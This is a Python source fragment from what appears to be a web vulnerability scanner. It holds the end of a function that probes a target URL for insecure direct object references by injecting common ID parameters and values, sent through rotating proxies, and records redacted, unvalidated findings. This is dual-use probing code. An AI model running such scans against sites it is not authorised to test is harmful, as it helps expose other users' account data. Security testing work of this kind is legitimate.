                test_result["interesting"] = is_interesting
                all_tests.append(test_result)

            except (requests.exceptions.ProxyError, requests.exceptions.Timeout):
                if current_proxy:
                    proxy_router.remove_dead_proxy(current_proxy)
                request_failures += 1
                continue
            except Exception as e:
                request_failures += 1
                if logger:
                    logger.add_log(tool_name, "WARNING", f"Error test ID {test_id}: {str(e)[:100]}")

    # Query Param ID Fuzzing with Proxy
    if not check_cancelled(logger):
        common_id_params = ["id", "user_id", "account_id", "record_id", "uid", "userid"]
        for param in common_id_params:
            if f"{param}=" not in url:
                for test_val in ["1", "2", "admin", "0"]:
                    if check_cancelled(logger):
                        break
                    sep = "&" if "?" in url else "?"
                    test_url = f"{url}{sep}{param}={test_val}"
                    rate_limiter.wait(domain)
                    current_proxy = proxy_router.get_proxy()
                    try:
                        resp = SESSION.get(test_url, headers=test_headers, **_proxy_kwargs(current_proxy), timeout=4)
                        if resp.status_code == 200 and len(resp.text) > 100:
                            body = resp.text[:300]
                            if any(k in body.lower() for k in ["email", "username", "profile", "account"]):
                                findings.append({
                                    "type": "IDOR via Query Param",
                                    "severity": "MEDIUM",
                                    "parameter": param,
                                    "test_url": test_url,
                                    "evidence": "Resource accessible via injected ID parameter",
                                    "response_preview": redact(body),
                                })
                    except (requests.exceptions.ProxyError, requests.exceptions.Timeout):
                        if current_proxy:
                            proxy_router.remove_dead_proxy(current_proxy)
                        request_failures += 1
                        continue
                    except Exception:
                        request_failures += 1
                        pass

    if logger:
        logger.add_log(tool_name, "WARNING" if findings else "SUCCESS", f"IDOR scan selesai. {len(all_tests)} tests, {len(findings)} findings.")

    observations: list[ObservationV1] = [ObservationV1(
        role="baseline",
        kind="idor_baseline",
        summary="IDOR baseline response recorded for observation-only analysis.",
        target_url=_safe_target(url),
        method="GET",
        status_code=baseline_status,
        metadata={
            "protocol": "http",
            "parser_context": "unknown",
            "resource_fingerprint": hashlib.sha256(_safe_target(url).encode()).hexdigest()[:32],
            "response_length": baseline_length,
            "observation_only": True,
            "identity_context_supplied": bool(cookies or auth_header),
        },
    )]
    for index, row in enumerate(all_tests[:200]):
        observations.append(ObservationV1(
            role="test",
            kind="idor_variant",
            summary="Object identifier variant response recorded; authorization validation is required.",
            target_url=_safe_target(str(row.get("test_url") or url)),
            method="GET",
            status_code=row.get("status_code"),
            metadata={
                "protocol": "http",
                "parser_context": "unknown",
                "sample_number": index,
                "original_id_present": bool(row.get("original_id")),
                "test_id_present": bool(row.get("test_id")),
                "response_length": int(row.get("response_length") or 0),
                "interesting": bool(row.get("interesting")),
                "observation_only": True,
                "validation_required": True,
            },
        ))

    metrics = {
        "protocol": "http",
        "parser_context": "unknown",
        "observation_only": True,
        "candidate_producer": False,
        "candidate_count": 0,
        "ids_extracted_count": len(extracted_ids),
        "id_locations": sorted({str(item.get("location") or "unknown") for item in extracted_ids}),
        "total_tests": len(all_tests),
        "signal_count": len(findings),
        "signal_types": sorted({str(item.get("type") or "idor_signal")[:100] for item in findings}),
        "request_failures": request_failures,
        "baseline_status": baseline_status,
        "session": session_metrics.get("session", {}),
        "session_action": session_metrics.get("session_action", "anonymous"),
        "interaction_log": session_metrics.get("interaction_log", []),
    }
    return ToolResultV1(
        tool_name="scan_idor",
        category="access_control",
        target=_safe_target(url),
        status="cancelled" if check_cancelled(logger) else "partial" if request_failures else "succeeded",
        inputs_redacted={
            "url": _safe_target(url),
            "cookies_supplied": bool(cookies),
            "auth_header_supplied": bool(auth_header),
        },
        summary=f"IDOR surface scan completed with {len(all_tests)} observations and {len(findings)} unvalidated signals; authorization replay owns candidate creation.",
        observations=observations,
        metrics=metrics,
    )
